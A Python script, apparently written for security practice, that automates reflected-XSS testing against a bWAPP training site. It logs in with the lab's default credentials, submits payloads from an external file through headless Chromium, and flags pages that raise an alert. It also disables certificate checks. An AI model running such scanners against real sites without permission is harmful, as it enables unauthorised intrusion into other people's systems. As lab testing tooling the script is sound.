import requests
from urllib.parse import urljoin, urlencode
from bs4 import BeautifulSoup
from pprint import pprint
from selenium import webdriver
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.service import Service
import urllib3
import shutil
import os


# HTTPS 경고 제거
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

base_url = "https://bwapp.hakhub.net"
target_url = f"{base_url}/xss_get.php"
login_url = f"{base_url}/login.php"
xss_payload_file = "xss.txt"

def get_cookie():
    with requests.Session() as s:
        data = {
            "login": "bee",
            "password": "bug",
            "security_level": "0",
            "form": "submit"
        }
        s.post(login_url, data=data, verify=False)
        return s.cookies.get_dict()

def load_driver():
    options = webdriver.ChromeOptions()
    options.binary_location = "/usr/bin/chromium"
    options.add_argument("--headless")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--ignore-certificate-errors")

    driver_path = shutil.which("chromedriver")
    if not driver_path:
        raise Exception("chromedriver not found. Install it with: sudo apt install chromium-driver")

    service = Service(driver_path)
    return webdriver.Chrome(service=service, options=options)

def get_forms(url, cookies):
    page = requests.get(url, cookies=cookies, verify=False)
    soup = BeautifulSoup(page.content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    details = {}
    action = form.attrs.get("action")
    method = form.attrs.get("method", "get").lower()
    inputs = []

    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        inputs.append({"type": input_type, "name": input_name})

    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def get_payloads():
    base_dir = os.path.dirname(__file__)
    project_root = os.path.abspath(os.path.join(base_dir, ".."))
    xss_payload_file = os.path.join(project_root, "payloads", "xss.txt")

    if not os.path.isfile(xss_payload_file):
        raise FileNotFoundError(f"xss payload not found: {xss_payload_file}\n"
                                "프로젝트 루트의 payloads/xss.txt가 있는지 확인하세요.")
    with open(xss_payload_file, "r", encoding="utf-8") as f:
        payloads = [l.strip() for l in f if l.strip()]
    return payloads

def submit_form(form_details, url, value, driver):
    target = urljoin(url, form_details["action"])
    data = {}

    for input_field in form_details["inputs"]:
        if input_field["type"] in ["text", "search"]:
            name = input_field.get("name")
            if name:
                data[name] = value

    try:
        if form_details["method"] == "get":
            full_url = f"{target}?{urlencode(data)}"
            driver.get(full_url)
        else:  # post
            js = """
            function post(path, params) {
                var form = document.createElement("form");
                form.method = "post";
                form.action = path;
                for (var key in params) {
                    var hidden = document.createElement("input");
                    hidden.type = "hidden";
                    hidden.name = key;
                    hidden.value = params[key];
                    form.appendChild(hidden);
                }
                document.body.appendChild(form);
                form.submit();
            }
            post(arguments[0], arguments[1]);
            """
            driver.get(target)
            driver.execute_script(js, target, data)

        WebDriverWait(driver, 0.5).until(EC.alert_is_present())
        alert = driver.switch_to.alert
        alert.accept()

        print("[[ Found XSS!! ]]")
        print(f"Method: {form_details['method'].upper()}")
        print("Payload:", value)
        print("Data:", data)
        print("URL:", target)
        print("=" * 50)

    except:
        pass

if __name__ == "__main__":
    cookies = get_cookie()
    print("Cookies:", cookies)
    driver = load_driver()

    driver.get(login_url)
    for name, val in cookies.items():
        driver.add_cookie({"name": name, "value": val})
    driver.get(target_url)

    forms = get_forms(target_url, cookies)
    payloads = get_payloads()

    for form in forms:
        form_details = get_form_details(form)
        for payload in payloads:
            submit_form(form_details, base_url, payload, driver)

    driver.quit()
